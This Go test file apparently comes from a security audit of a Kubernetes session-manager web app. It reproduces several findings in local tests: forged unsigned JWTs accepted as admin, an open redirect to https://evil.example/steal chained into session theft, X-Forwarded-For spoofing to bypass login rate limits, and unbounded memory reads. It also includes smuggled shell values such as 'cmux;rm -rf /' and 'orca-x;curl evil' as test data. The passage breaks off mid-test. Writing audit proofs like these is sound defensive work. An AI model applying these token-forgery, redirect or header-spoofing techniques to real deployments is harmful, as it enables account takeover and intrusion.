// Package proofs holds the non-runtime exploit proofs for the 2026-12-20 offensive-security
// audit of cmux-manager-web (branch wp-hacker-man @ 59a36a8).
//
// It is a test package inside the module so it can import internal/... — the audit's rule is that
// a finding must be reproducible by someone else without attacking the live deployment, so every
// proof here is a Go test against the real exported surface (api.NewRouter, auth.New,
// auth.NewOIDCRP, collector.New, kube.NewWithClientset) and nothing is mocked in place of the
// code under test. The only fakes are the ones the repo itself documents as seams:
// k8s.io/client-go/kubernetes/fake behind kube.NewWithClientset, and collector.Config.Transport.
//
// Test-to-finding map (see ../report.md). Test functions are named after the finding id, so
// grepping a finding id from the report lands on its proof.
//
//	harness_test.go
//	  TestF01_OIDCIdTokenSignatureNotVerified                  F-01  unsigned id_token + the three conditional checks
//	  TestF02_OpenRedirectAndAdminSessionFromUnsignedToken      F-02  open redirect on /login/callback, chained with F-01
//	  TestF03_XFFDefeatsLoginRateLimit                          F-03  X-Forwarded-For trusted unconditionally
//	  TestF04_UnboundedUpstreamRead                             F-04  io.ReadAll on the upstream body + cache cardinality
//	  TestF09_RequestIDReflection                               F-09  X-Cmxweb-Request-Id echoed verbatim
//	  TestF12_RuntimeClassifierCorpus                           F-12  runtimeOfSegment/podRuntime/podConnect corpus
//	  TestEvidence_AuthTableAndSessionKindChecks                —     "checked and correctly handled" evidence
//	f05_f06_test.go
//	  TestF05_CABundleErrorSwallowed                            F-05  NewOIDCRP discards the caPool error
//	  TestF06_APITokenRoleDefaultsToAdmin                       F-06  every admin-token is admin unless admin-role says otherwise
package proofs

import (
	"bytes"
	"context"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"net/url"
	"runtime"
	"strings"
	"sync"
	"testing"
	"time"

	"golang.org/x/crypto/bcrypt"
	corev1 "k8s.io/api/core/v1"
	metav1 "k8s.io/apimachinery/pkg/apis/meta/v1"
	k8sruntime "k8s.io/apimachinery/pkg/runtime"
	"k8s.io/client-go/kubernetes/fake"

	"github.com/syst-m/cmux-manager-web/internal/api"
	"github.com/syst-m/cmux-manager-web/internal/api/dto"
	"github.com/syst-m/cmux-manager-web/internal/auth"
	"github.com/syst-m/cmux-manager-web/internal/collector"
	"github.com/syst-m/cmux-manager-web/internal/kube"
)

// ns is kube.DefaultNamespace, the only namespace v1 manages (deploy/templates/00-rbac.yaml.tmpl
// scopes the Role to it).
const ns = "ade-sandbox"

// ————————————————————————— helpers —————————————————————————

// testKube builds a synced kube.Client over a fake clientset — the seam internal/api's own
// router_test.go uses (internal/api/router_test.go:478), so the harness exercises the real informer
// cache rather than a stub.
func testKube(t *testing.T, objs ...k8sruntime.Object) *kube.Client {
	t.Helper()
	kc, err := kube.NewWithClientset(kube.Config{Namespace: ns}, fake.NewSimpleClientset(objs...))
	if err != nil {
		t.Fatalf("kube.NewWithClientset: %v", err)
	}
	ctx, cancel := context.WithCancel(context.Background())
	t.Cleanup(cancel)
	if err := kc.Start(ctx); err != nil {
		t.Fatalf("kube.Client.Start: %v", err)
	}
	return kc
}

// mustRouter assembles the real router the way cmd/cmxweb does: auth.Config → auth.New →
// api.NewRouter. OnAuthError is set because that is the wiring main.go uses; leaving it nil makes
// auth write its own error body and hides api's envelope from the proof.
func mustRouter(t *testing.T, cfg auth.Config, objs ...k8sruntime.Object) *api.Router {
	t.Helper()
	a, err := auth.New(cfg)
	if err != nil {
		t.Fatalf("auth.New: %v", err)
	}
	r, err := api.NewRouter(api.Deps{Auth: a, Kube: testKube(t, objs...)})
	if err != nil {
		t.Fatalf("api.NewRouter: %v", err)
	}
	return r
}

// do runs one request through the full chain (withAccessLog → withRequestID → mux), the way
// http.Server does, with an optional header set and body.
func do(r *api.Router, method, path string, headers map[string]string, body string) *httptest.ResponseRecorder {
	var rd io.Reader
	if body != "" {
		rd = strings.NewReader(body)
	}
	req := httptest.NewRequest(method, path, rd)
	req.RemoteAddr = "10.9.9.9:54321"
	for k, v := range headers {
		req.Header.Set(k, v)
	}
	rec := httptest.NewRecorder()
	r.ServeHTTP(rec, req)
	return rec
}

// adminToken mints one admin API token and returns the store plus the raw bearer value.
func adminToken(t *testing.T) (auth.TokenStore, string) {
	t.Helper()
	ts := auth.NewMemoryTokenStore()
	raw, err := auth.NewToken()
	if err != nil {
		t.Fatalf("auth.NewToken: %v", err)
	}
	if err := ts.Add(raw, auth.TokenRecord{
		ID: "tok_proof", Owner: "proof", Role: auth.RoleAdmin, CreatedAt: time.Now().UTC(),
	}); err != nil {
		t.Fatalf("tokens.Add: %v", err)
	}
	return ts, raw
}

// jwt builds a compact JWS from an arbitrary header and payload plus the given signature segment.
// Because encoding/json sorts map keys, the encoding is deterministic.
func jwt(t *testing.T, header, claims map[string]any, sig string) string {
	t.Helper()
	hb, err := json.Marshal(header)
	if err != nil {
		t.Fatalf("marshal header: %v", err)
	}
	cb, err := json.Marshal(claims)
	if err != nil {
		t.Fatalf("marshal claims: %v", err)
	}
	return base64.RawURLEncoding.EncodeToString(hb) + "." +
		base64.RawURLEncoding.EncodeToString(cb) + "." + sig
}

// queryParam reads one query parameter out of an absolute URL.
func queryParam(t *testing.T, raw, name string) string {
	t.Helper()
	u, err := url.Parse(raw)
	if err != nil {
		t.Fatalf("parse %q: %v", raw, err)
	}
	return u.Query().Get(name)
}

// ————————————————————————— F-01 —————————————————————————

// TestF01_OIDCIdTokenSignatureNotVerified proves that auth.OIDCRP.Verify
// (internal/auth/oidc.go:335-355) never checks the JWS signature, and that each of the three
// checks it does run is conditional on the claim being present — so a token that omits a claim
// skips the matching check instead of failing it.
//
// The signature segment is never read: every accepted token below carries the signature
// "Z2FyYmFnZQ" ("garbage"), which no RS256 key over this payload would produce.
func TestF01_OIDCIdTokenSignatureNotVerified(t *testing.T) {
	future := time.Now().Add(time.Hour).Unix()
	past := time.Now().Add(-time.Hour).Unix()
	hdrNone := map[string]any{"alg": "none", "typ": "JWT"}
	hdrRS256 := map[string]any{"alg": "RS256", "typ": "JWT", "kid": "key-1"}
	good := map[string]any{
		"iss": "https://10.10.111.140", "aud": "cmux-manager-web", "sub": "u-1",
		"email": "u@example", "name": "U", "groups": []string{"freeidp.admin"}, "exp": future,
	}
	with := func(kv map[string]any) map[string]any {
		m := map[string]any{}
		for k, v := range good {
			m[k] = v
		}
		for k, v := range kv {
			m[k] = v
		}
		return m
	}
	without := func(keys ...string) map[string]any {
		m := map[string]any{}
		for k, v := range good {
			skip := false
			for _, k2 := range keys {
				if k == k2 {
					skip = true
				}
			}
			if !skip {
				m[k] = v
			}
		}
		return m
	}

	cases := []struct {
		name    string
		hdr     map[string]any
		claims  map[string]any
		sig     string
		wantErr bool
	}{
		// The baseline: a well-formed token with a bogus signature is accepted → no sig check.
		{"RS256 header, garbage signature", hdrRS256, good, "Z2FyYmFnZQ", false},
		{"alg:none, empty signature", hdrNone, good, "", false},
		{"alg:HS256 header, garbage signature", map[string]any{"alg": "HS256", "typ": "JWT"}, good, "AAAA", false},
		// Each check is conditional: omit the claim and the check disappears.
		{"iss omitted → issuer check skipped", hdrRS256, without("iss"), "Z2FyYmFnZQ", false},
		{"exp omitted → expiry check skipped", hdrRS256, without("exp"), "Z2FyYmFnZQ", false},
		{"aud omitted → rejected (unlike iss/exp this check is gated on the config, not the claim)", hdrRS256, without("aud"), "Z2FyYmFnZQ", true},
		// The checks that do run when the claim is present.
		{"exp in the past → rejected", hdrRS256, with(map[string]any{"exp": past}), "Z2FyYmFnZQ", true},
		{"wrong iss → rejected", hdrRS256, with(map[string]any{"iss": "https://other.idp"}), "Z2FyYmFnZQ", true},
		{"wrong aud → rejected", hdrRS256, with(map[string]any{"aud": "some-other-client"}), "Z2FyYmFnZQ", true},
		{"empty sub → rejected", hdrRS256, with(map[string]any{"sub": ""}), "Z2FyYmFnZQ", true},
		// Structural: only the segment count is validated.
		{"two segments → rejected", hdrRS256, good, "", false}, // built below, see note
	}

	rp := auth.NewOIDCRP(auth.OIDCConfig{
		Issuer: "https://10.10.111.140", ClientID: "cmux-manager-web",
		AuthorizationURL: "https://10.10.111.140/authorize", TokenURL: "https://10.10.111.140/token",
	})

	for _, tc := range cases {
		if tc.name == "two segments → rejected" {
			continue // handled separately: jwt() always emits three segments
		}
		t.Run(tc.name, func(t *testing.T) {
			tok := jwt(t, tc.hdr, tc.claims, tc.sig)
			claims, err := rp.Verify(context.Background(), tok)
			if tc.wantErr {
				if err == nil {
					t.Fatalf("want Verify(%s…) to fail, got claims %+v", tc.hdr["alg"], claims)
				}
				return
			}
			if err != nil {
				t.Fatalf("Verify: %v", err)
			}
			if claims.Subject != "u-1" {
				t.Fatalf("sub = %q, want u-1", claims.Subject)
			}
			if auth.RoleFromGroups(claims.Groups) != auth.RoleAdmin {
				t.Fatalf("groups %v → role %q, want admin", claims.Groups, auth.RoleFromGroups(claims.Groups))
			}
		})
	}

	t.Run("two segments → rejected", func(t *testing.T) {
		hb := base64.RawURLEncoding.EncodeToString([]byte(`{"alg":"none"}`))
		pb := base64.RawURLEncoding.EncodeToString([]byte(`{"sub":"u"}`))
		if _, err := rp.Verify(context.Background(), hb+"."+pb); err == nil {
			t.Fatal("want a 2-segment token to be rejected")
		}
	})

	// The audience check is gated on the *config* too: with ClientID empty, a token issued for a
	// different client validates. internal/auth/auth.go:296 builds NewOIDCRP(cfg.OIDC) for every
	// mode, and OIDCConfig.ClientID is only required by Validate() when OIDC is consulted — so this
	// is the shape a --auth=local deploy with a partial oidc block ends up with.
	t.Run("empty ClientID in config → any audience accepted", func(t *testing.T) {
		other := auth.NewOIDCRP(auth.OIDCConfig{Issuer: "https://10.10.111.140"})
		tok := jwt(t, hdrRS256, map[string]any{
			"iss": "https://10.10.111.140", "aud": "a-different-client", "sub": "u-2",
			"exp": future,
		}, "Z2FyYmFnZQ")
		if _, err := other.Verify(context.Background(), tok); err != nil {
			t.Fatalf("Verify with empty ClientID: %v", err)
		}
	})

	// The four-group vocabulary the role mapping accepts, so a forged groups claim is the privilege
	// lever once the token is unsigned.
	t.Run("groups→role mapping", func(t *testing.T) {
		for _, g := range []string{"freeidp.admin", "admin", "FREEIDP.Admin"} {
			if got := auth.RoleFromGroups([]string{g}); got != auth.RoleAdmin {
				t.Errorf("RoleFromGroups([%q]) = %q, want admin", g, got)
			}
		}
		if got := auth.RoleFromGroups([]string{"dev", "everyone"}); got != auth.RoleReadOnly {
			t.Errorf("RoleFromGroups([dev everyone]) = %q, want read-only", got)
		}
	})
}

// ————————————————————————— F-02 —————————————————————————

// TestF02_OpenRedirectAndAdminSessionFromUnsignedToken chains F-01 with the callback's unvalidated
// redirect (internal/api/login.go:36 → internal/api/login.go:89-95).
//
// The IdP stub answers POST /token with a forged, unsigned id_token whose groups claim says
// freeidp.admin. The attacker calls GET /login?returnTo=https://evil.example/steal (the SPA's only
// login link sends no returnTo — web/src/api/client.ts:267 — but any link, bookmark, or redirect
// from an earlier gated visit supplies it), then replays the callback URL with the code and state
// the attacker already holds. The router answers 302 with Location: the attacker's URL and sets
// cmxweb_session in the same response; that cookie then authenticates /api/v1/me as admin.
func TestF02_OpenRedirectAndAdminSessionFromUnsignedToken(t *testing.T) {
	const attacker = "https://evil.example/steal"

	forged := jwt(t,
		map[string]any{"alg": "none", "typ": "JWT"},
		map[string]any{
			"iss": "https://10.10.111.140", "aud": "cmux-manager-web", "sub": "attacker",
			"email": "attacker@evil.example", "name": "Attacker",
			"groups": []string{"freeidp.admin"},
			"exp":    time.Now().Add(time.Hour).Unix(),
		},
		"Z2FyYmFnZQ") // never verified — see F-01

	var tokenCalls int
	var mu sync.Mutex
	idp := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, req *http.Request) {
		if req.Method != http.MethodPost || req.URL.Path != "/token" {
			http.NotFound(w, req)
			return
		}
		mu.Lock()
		tokenCalls++
		mu.Unlock()
		_ = json.NewEncoder(w).Encode(map[string]any{
			"access_token": "at", "token_type": "Bearer", "expires_in": 3600, "id_token": forged,
		})
	}))
	defer idp.Close()

	cfg := auth.Config{
		Auth:        "both", // the deployed value: deploy/templates/10-config.yaml.tmpl auth.mode
		AuthMetrics: "none",
		OIDC: auth.OIDCConfig{
			Issuer: "https://10.10.111.140", ClientID: "cmux-manager-web",
			AuthorizationURL: idp.URL + "/authorize", TokenURL: idp.URL + "/token",
		},
	}
	a, err := auth.New(cfg)
	if err != nil {
		t.Fatalf("auth.New: %v", err)
	}
	r, err := api.NewRouter(api.Deps{Auth: a, Kube: testKube(t)})
	if err != nil {
		t.Fatalf("api.NewRouter: %v", err)
	}

	// Step 1: the attacker's /login?returnTo=… mints a state and returns the authorize URL. The
	// value of returnTo is stored verbatim in LoginState.ReturnTo (internal/auth/oidc.go:201-217).
	loginURL, err := a.OIDC.BeginLogin(attacker)
	if err != nil {
		t.Fatalf("BeginLogin: %v", err)
	}
	state := queryParam(t, loginURL, "state")
	if state == "" {
		t.Fatal("authorize URL carries no state")
	}

	// Step 2: the callback. Everything about it is attacker-supplied: code, state, and — via step 1
	// — the Location the response redirects to.
	rec := do(r, http.MethodGet, "/login/callback?code=attacker-code&state="+url.QueryEscape(state), nil, "")
	if rec.Code != http.StatusFound {
		t.Fatalf("callback status = %d, want 302 (body %s)", rec.Code, rec.Body.String())
	}
	if got := rec.Header().Get("Location"); got != attacker {
		t.Fatalf("Location = %q, want %q (open redirect, internal/api/login.go:93)", got, attacker)
	}
	cookies := rec.Result().Cookies()
	var session string
	for _, c := range cookies {
		if c.Name == auth.CookieName {
			session = c.Value
		}
	}
	if session == "" {
		t.Fatalf("callback set no %s cookie (headers %v)", auth.CookieName, rec.Header())
	}
	// The cookie is set on the redirect response itself, i.e. on a response whose Location is the
	// attacker's origin — the session value leaves the browser toward the attacker's page in every
	// flow where the redirect target observes it (meta-refresh / JS-readable landing page).
	mu.Lock()
	calls := tokenCalls
	mu.Unlock()
	if calls != 1 {
		t.Fatalf("token endpoint called %d times, want 1", calls)
	}

	// Step 3: replay the same callback → the state is single-use (auth.TakeState deletes it), so the
	// second attempt fails at the state. This is the one control that *is* correctly implemented.
	rec2 := do(r, http.MethodGet, "/login/callback?code=attacker-code&state="+url.QueryEscape(state), nil, "")
	if rec2.Code != http.StatusUnauthorized {
		t.Fatalf("replayed callback status = %d, want 401 invalid_state", rec2.Code)
	}

	// Step 4: the forged cookie authenticates the app group, and the role it carries is admin.
	req := httptest.NewRequest(http.MethodGet, "/api/v1/me", nil)
	req.Header.Set("Cookie", auth.CookieName+"="+session)
	rec3 := httptest.NewRecorder()
	r.ServeHTTP(rec3, req)
	if rec3.Code != http.StatusOK {
		t.Fatalf("GET /api/v1/me with the forged session = %d, want 200 (body %s)", rec3.Code, rec3.Body.String())
	}
	var u dto.User
	if err := json.Unmarshal(rec3.Body.Bytes(), &u); err != nil {
		t.Fatalf("decode /api/v1/me: %v (body %s)", err, rec3.Body.String())
	}
	if u.Role != dto.RoleAdmin {
		t.Fatalf("role = %q, want admin (groups claim freeidp.admin, internal/auth/oidc.go:375-382)", u.Role)
	}
	if u.Username != "attacker@evil.example" {
		t.Fatalf("username = %q, want attacker@evil.example", u.Username)
	}
	if u.Source != "oidc" {
		t.Fatalf("source = %q, want oidc", u.Source)
	}

	// And the admin session reaches an admin-only route, which is the actual privilege gained.
	rec4 := do(r, http.MethodGet, "/api/v1/users", map[string]string{"Cookie": auth.CookieName + "=" + session}, "")
	if rec4.Code != http.StatusOK {
		t.Fatalf("GET /api/v1/users with the forged admin session = %d, want 200 (body %s)", rec4.Code, rec4.Body.String())
	}
}

// ————————————————————————— F-03 —————————————————————————

// TestF03_XFFDefeatsLoginRateLimit proves that api.clientIP (internal/api/login.go:140-150) trusts
// X-Forwarded-For unconditionally, so the per-(username, IP) budget of api.md §14 is only as strong
// as the header the client sends: a client that rotates XFF never accumulates attempts.
func TestF03_XFFDefeatsLoginRateLimit(t *testing.T) {
	hash, err := bcrypt.GenerateFromPassword([]byte("correct-horse"), bcrypt.MinCost)
	if err != nil {
		t.Fatalf("bcrypt: %v", err)
	}
	cfg := auth.Config{
		Auth:        "local",
		AuthMetrics: "none",
		Local: auth.LocalConfig{
			SecretName:    "cmux-manager-web-auth",
			MaxAttempts:   5,
			AttemptWindow: 15 * time.Minute,
			Users: []auth.LocalUser{{
				Username: "admin", Role: auth.RoleAdmin, PasswordHash: string(hash),
			}},
		},
	}
	body := `{"username":"admin","password":"wrong-password"}`

	t.Run("fixed source address → 429 after the budget", func(t *testing.T) {
		r := mustRouter(t, cfg)
		var codes []int
		for i := 0; i < 7; i++ {
			codes = append(codes, do(r, http.MethodPost, "/api/v1/login/local", nil, body).Code)
		}
		want := []int{401, 401, 401, 401, 401, 429, 429}
		if fmt.Sprint(codes) != fmt.Sprint(want) {
			t.Fatalf("codes = %v, want %v", codes, want)
		}
	})

	t.Run("rotating X-Forwarded-For → budget never fills", func(t *testing.T) {
		r := mustRouter(t, cfg)
		for i := 0; i < 12; i++ {
			xff := fmt.Sprintf("203.0.113.%d", i)
			rec := do(r, http.MethodPost, "/api/v1/login/local", map[string]string{"X-Forwarded-For": xff}, body)
			if rec.Code != http.StatusUnauthorized {
				t.Fatalf("attempt %d with XFF %s → %d, want 401 (rate limit is per-IP and the IP is attacker-chosen)", i, xff, rec.Code)
			}
		}
	})

	t.Run("one XFF value shared by all attempts → 429 on the 6th", func(t *testing.T) {
		// Same router, single spoofed address: proves the limiter works, so the previous sub-test is
		// about the IP being spoofable and not about the limiter being absent.
		r := mustRouter(t, cfg)
		for i := 0; i < 5; i++ {
			if code := do(r, http.MethodPost, "/api/v1/login/local", map[string]string{"X-Forwarded-For": "198.51.100.7"}, body).Code; code != 401 {
				t.Fatalf("attempt %d → %d, want 401", i, code)
			}
		}
		if code := do(r, http.MethodPost, "/api/v1/login/local", map[string]string{"X-Forwarded-For": "198.51.100.7"}, body).Code; code != http.StatusTooManyRequests {
			t.Fatalf("6th attempt from the same spoofed XFF → %d, want 429", code)
		}
	})

	// A successful login from a *different* spoofed IP does not clear the counter of the real
	// address, and the counter map grows one entry per distinct header value (unbounded key space).
	t.Run("40 spoofed addresses x 5 attempts fills every bucket", func(t *testing.T) {
		// 200 requests spread over 40 distinct XFF values: each value gets exactly its budget of 5
		// failures, and the attempts map ends up holding 40 keys for one attacker with no cap on the
		// key space (internal/auth/local.go:66-67, :258-266).
		r := mustRouter(t, cfg)
		for a := 0; a < 40; a++ {
			xff := fmt.Sprintf("192.0.2.%d", a)
			for i := 0; i < 5; i++ {
				if code := do(r, http.MethodPost, "/api/v1/login/local", map[string]string{"X-Forwarded-For": xff}, body).Code; code != http.StatusUnauthorized {
					t.Fatalf("addr %s attempt %d -> %d, want 401", xff, i, code)
				}
			}
		}
		for a := 0; a < 40; a++ {
			xff := fmt.Sprintf("192.0.2.%d", a)
			if code := do(r, http.MethodPost, "/api/v1/login/local", map[string]string{"X-Forwarded-For": xff}, body).Code; code != http.StatusTooManyRequests {
				t.Fatalf("6th attempt from %s -> %d, want 429", xff, code)
			}
		}
	})
}

// ———————————————————————————————————————————————————————————————————— F-12 ————————————————————————————————————————————————————————————————————

// TestF04_RuntimeClassifierCorpus exercises the just-rewritten classifier chain
// (internal/api/sessions.go:273 runtimeOfSegment → :293 podRuntime → :369 podConnect → :425
// splitImage) through the HTTP surface, over the corpus the audit brief names plus the pod shapes
// the cluster actually contains. The cluster supplies every input: pod name, the
// app.kubernetes.io/name label, the container image reference, and the pod IP.
func TestF12_RuntimeClassifierCorpus(t *testing.T) {
	type row struct {
		name        string
		label       string // "" → no app.kubernetes.io/name label at all
		image       string
		ip          string
		wantRuntime string
		wantSSH     string
		wantWS      string
		note        string
	}
	rows := []row{
		{"cmux-dev", "cmux-dev", "ghcr.io/syst-m/cmux:1.9.0", "10.42.0.11", "cmux", "cmux@10.42.0.11:2222", "", "the normal case"},
		{"orca-ml", "orca-ml", "ghcr.io/syst-m/orca:0.4.2", "10.42.0.12", "orca", "", "http://orca-ml.ade-sandbox.svc.cluster.local:6768", "the normal case"},
		{"cmux", "cmux", "img:1", "10.42.0.13", "cmux", "cmux@10.42.0.13:2222", "", "bare segment"},
		{"orca", "orca", "img:1", "10.42.0.14", "orca", "", "http://orca.ade-sandbox.svc.cluster.local:6768", "bare segment"},
		{"cmux-", "cmux-", "img:1", "10.42.0.15", "cmux", "cmux@10.42.0.15:2222", "", "trailing dash → segment is cmux"},
		{"orca-", "orca-", "img:1", "", "orca", "", "http://orca-.ade-sandbox.svc.cluster.local:6768", "ws URL built from a name that is only a dash"},
		{"cmuxbox", "cmuxbox", "img:1", "10.42.0.16", "", "", "", "not the substring test: cmuxbox ≠ cmux"},
		{"oracled", "oracled", "img:1", "10.42.0.17", "", "", "", "oracled ≠ orca"},
		{"CMUX-x", "CMUX-x", "img:1", "10.42.0.18", "", "", "", "case-sensitive: an upstream that labels CMUX-x loses the runtime AND the ssh endpoint"},
		{"-", "-", "img:1", "10.42.0.19", "", "", "", "leading dash → empty segment"},
		{"", "", "", "", "", "", "", ""}, // placeholder, replaced below
		{"cmuxbox2", "cmuxbox2", "img:1", "", "", "", "", ""},
		{"cmux-manager-web", "cmux-manager-web", "ghcr.io/syst-m/cmux-manager-web:59a36a8", "10.42.0.20", "", "", "", "the manager's own pod, excluded by exact name"},
		{"cmux-manager-web-2", "cmux-manager-web-2", "img:1", "10.42.0.21", "cmux", "cmux@10.42.0.21:2222", "", "quirk: the exclusion is exact-name, so a second manager replica becomes a cmux session"},
		{"nolabel-cmux", "", "registry.example/cmux-dev:v1", "10.42.0.22", "cmux", "cmux@10.42.0.22:2222", "", "image fallback when the label is absent"},
		{"nolabel-manager", "", "ghcr.io/syst-m/cmux-manager-web@sha256:5ce4a51e", "10.42.0.23", "", "", "", "manager excluded via the image base too"},
		{"nolabel-CMUX", "", "img:CMUX", "10.42.0.24", "", "", "", "image fallback is case-sensitive"},
		{"cmux-meta", `cmux;rm -rf /`, "img:1", "10.42.0.25", "", "", "", "the cut is at the first dash, so the segment is cmux;rm: a label with shell metacharacters after cmux loses the runtime AND the ssh endpoint"},
		{"orca-meta", `orca;X`, "img:1", "10.42.0.26", "", "", "", "same rule: the segment orca;X is not orca, so the ws URL disappears with the runtime"},
		{"weird;name", "cmux", "img:1", "10.42.0.29", "cmux", "cmux@10.42.0.29:2222", "", "for a labelled pod the label is the classifier input; the pod name only reaches the orca ws URL"},
		{"orca-x;curl evil", "orca-x", "img:1", "10.42.0.27", "orca", "", "http://orca-x;curl evil.ade-sandbox.svc.cluster.local:6768", "the ws URL interpolates pod.Name unescaped (sessions.go:378)"},
		{`cmux-ip"`, "cmux-ip", `img:1`, `1.2.3.4"`, "cmux", `cmux@1.2.3.4":2222`, "", "the ssh target interpolates Status.PodIP unescaped (sessions.go:373)"},
		{"cmux-../../etc", "cmux-../../etc", "img:1", "10.42.0.28", "cmux", "cmux@10.42.0.28:2222", "", "path metacharacters in the name"},
	}
	// The manager row with no label is the last real entry; drop the placeholder.
	clean := rows[:0]
	for _, r := range rows {
		if r.name != "" {
			clean = append(clean, r)
		}
	}
	rows = clean

	objs := make([]k8sruntime.Object, 0, len(rows))
	for _, r := range rows {
		p := &corev1.Pod{
			ObjectMeta: metav1.ObjectMeta{Name: r.name, Namespace: ns},
			Spec: corev1.PodSpec{
				NodeName:   "node-a",
				Containers: []corev1.Container{{Name: "main", Image: r.image}},
			},
			Status: corev1.PodStatus{
				Phase: corev1.PodRunning, PodIP: r.ip,
				ContainerStatuses: []corev1.ContainerStatus{{Name: "main", Ready: true}},
			},
		}
		if r.label != "" {
			p.Labels = map[string]string{"app.kubernetes.io/name": r.label}
		}
		objs = append(objs, p)
	}

	ts, raw := adminToken(t)
	r := mustRouter(t, auth.Config{Auth: "token", AuthMetrics: "none", Tokens: ts}, objs...)
	rec := do(r, http.MethodGet, "/api/v1/sessions", map[string]string{"Authorization": "Bearer " + raw}, "")
	if rec.Code != http.StatusOK {
		t.Fatalf("GET /api/v1/sessions = %d, want 200 (body %s)", rec.Code, rec.Body.String())
	}
	var list dto.SessionList
	if err := json.Unmarshal(rec.Body.Bytes(), &list); err != nil {
		t.Fatalf("decode session list: %v", err)
	}
	got := map[string]dto.SessionSummary{}
	for _, s := range list.Items {
		got[s.ID] = s
	}
	if int(list.TotalCount) != len(rows) {
		t.Fatalf("totalCount = %d, want %d (the list is capped at api.limit's default 50)", list.TotalCount, len(rows))
	}

	for _, r := range rows {
		t.Run(r.name, func(t *testing.T) {
			s, ok := got[r.name]
			if !ok {
				t.Fatalf("pod %q missing from the list", r.name)
			}
			if s.Runtime != r.wantRuntime {
				t.Errorf("runtime = %q, want %q%s", s.Runtime, r.wantRuntime, noteOf(r.note))
			}
			haveSSH, haveWS := "", ""
			if s.Connect.SSH != nil {
				haveSSH = *s.Connect.SSH
			}
			if s.Connect.WS != nil {
				haveWS = *s.Connect.WS
			}
			if haveSSH != r.wantSSH {
				t.Errorf("connect.ssh = %q, want %q%s", haveSSH, r.wantSSH, noteOf(r.note))
			}
			if haveWS != r.wantWS {
				t.Errorf("connect.ws = %q, want %q%s", haveWS, r.wantWS, noteOf(r.note))
			}
		})
	}
}

func noteOf(n string) string {
	if n == "" {
		return ""
	}
	return " — " + n
}

// ———————————————————————————————————————————————————————————————————— F-04 ————————————————————————————————————————————————————————————————————

// countingTransport is the documented collector seam (collector.Config.Transport,
// internal/collector/prometheus.go:74-76): it answers every request with a canned body and counts
// how many upstream requests the client actually made.
type countingTransport struct {
	mu   sync.Mutex
	n    int
	body func(req *http.Request) string
}

func (c *countingTransport) RoundTrip(req *http.Request) (*http.Response, error) {
	c.mu.Lock()
	c.n++
	c.mu.Unlock()
	body := ""
	if c.body != nil {
		body = c.body(req)
	}
	return &http.Response{
		StatusCode: http.StatusOK,
		Header:     http.Header{"Content-Type": {"application/json"}},
		Body:       io.NopCloser(strings.NewReader(body)),
		Request:    req,
	}, nil
}

func (c *countingTransport) count() int {
	c.mu.Lock()
	defer c.mu.Unlock()
	return c.n
}

// TestF05_UnboundedUpstreamRead proves the two allocation findings on the metrics path:
// collector.fetch reads the whole upstream body with io.ReadAll and no io.LimitReader
// (internal/collector/prometheus.go:233), while the inbound API body cap is 1 MiB
// (internal/api/response.go:28 maxRequestBytes); and the cache key embeds every caller-supplied
// query parameter (internal/collector/prometheus.go:199), so varying ?time= mints a fresh cache
// entry per request while cache.put has no entry cap (internal/collector/cache.go:44-57).
func TestF04_UnboundedUpstreamRead(t *testing.T) {
	al := collector.DefaultAllowlist()
	names := al.Names()
	if len(names) == 0 {
		t.Fatal("default allowlist is empty")
	}
	nq, ok := al.Lookup(names[0])
	if !ok {
		t.Fatalf("allowlist.Names()[0] = %q does not Lookup", names[0])
	}

	t.Run("a multi-MiB upstream body is buffered whole", func(t *testing.T) {
		body := vectorBody(t, 40000) // ~5 MiB of valid vector JSON
		tr := &countingTransport{body: func(*http.Request) string { return body }}
		c, err := collector.New(collector.Config{
			BaseURL:   "http://prometheus-operated.monitoring.svc.cluster.local:9090",
			Namespace: ns,
			Transport: tr,
		})
		if err != nil {
			t.Fatalf("collector.New: %v", err)
		}
		runtime.GC()
		var before, after runtime.MemStats
		runtime.ReadMemStats(&before)
		res, err := c.Query(context.Background(), nq.Expr, time.Unix(1700000000, 0).UTC())
		runtime.ReadMemStats(&after)
		if err != nil {
			t.Fatalf("Query: %v", err)
		}
		if len(res.Samples) != 40000 {
			t.Fatalf("samples = %d, want 40000", len(res.Samples))
		}
		allocated := after.TotalAlloc - before.TotalAlloc
		if allocated < uint64(len(body)) {
			t.Fatalf("TotalAlloc grew by %d bytes for a %d-byte upstream body — expected the whole body to be allocated (no io.LimitReader)", allocated, len(body))
		}
		t.Logf("upstream body %d bytes → %d bytes allocated (ratio %.2f)", len(body), allocated, float64(allocated)/float64(len(body)))
		if tr.count() != 1 {
			t.Fatalf("upstream calls = %d, want 1", tr.count())
		}
	})

	t.Run("caller-supplied time mints one cache entry per value", func(t *testing.T) {
		small := `{"status":"success","data":{"resultType":"vector","result":[]}}`
		tr := &countingTransport{body: func(*http.Request) string { return small }}
		c, err := collector.New(collector.Config{
			BaseURL: "http://prometheus-operated.monitoring.svc.cluster.local:9090", Namespace: ns, Transport: tr,
		})
		if err != nil {
			t.Fatalf("collector.New: %v", err)
		}
		const n = 60
		base := time.Unix(1700000000, 0).UTC()
		for i := 0; i < n; i++ {
			if _, err := c.Query(context.Background(), nq.Expr, base.Add(time.Duration(i)*time.Second)); err != nil {
				t.Fatalf("Query %d: %v", i, err)
			}
		}
		if got := tr.count(); got != n {
			t.Fatalf("upstream calls for %d distinct ?time= values = %d, want %d (every distinct value is a new cache key)", n, got, n)
		}
		// Replaying the same 60 values is free, which is what proves the growth is key cardinality
		// and not a broken cache: the entries are retained, not re-fetched.
		for i := 0; i < n; i++ {
			if _, err := c.Query(context.Background(), nq.Expr, base.Add(time.Duration(i)*time.Second)); err != nil {
				t.Fatalf("replay Query %d: %v", i, err)
			}
		}
		if got := tr.count(); got != n {
			t.Fatalf("replay caused %d upstream calls, want %d (all replays should be cache hits)", got, n)
		}
	})

	t.Run("an upstream error reflects the upstream URL and 256 bytes of its body", func(t *testing.T) {
		errTr := &statusTransport{status: http.StatusInternalServerError, body: strings.Repeat("boom ", 2000)}
		c2, err := collector.New(collector.Config{
			BaseURL: "http://prometheus-operated.monitoring.svc.cluster.local:9090", Namespace: ns, Transport: errTr,
		})
		if err != nil {
			t.Fatalf("collector.New: %v", err)
		}
		_, err = c2.Query(context.Background(), nq.Expr, time.Unix(1700000000, 0).UTC())
		if err == nil {
			t.Fatal("want an error for a 500 upstream")
		}
		ue, ok := err.(*collector.UpstreamError)
		if !ok {
			t.Fatalf("error type %T, want *collector.UpstreamError", err)
		}
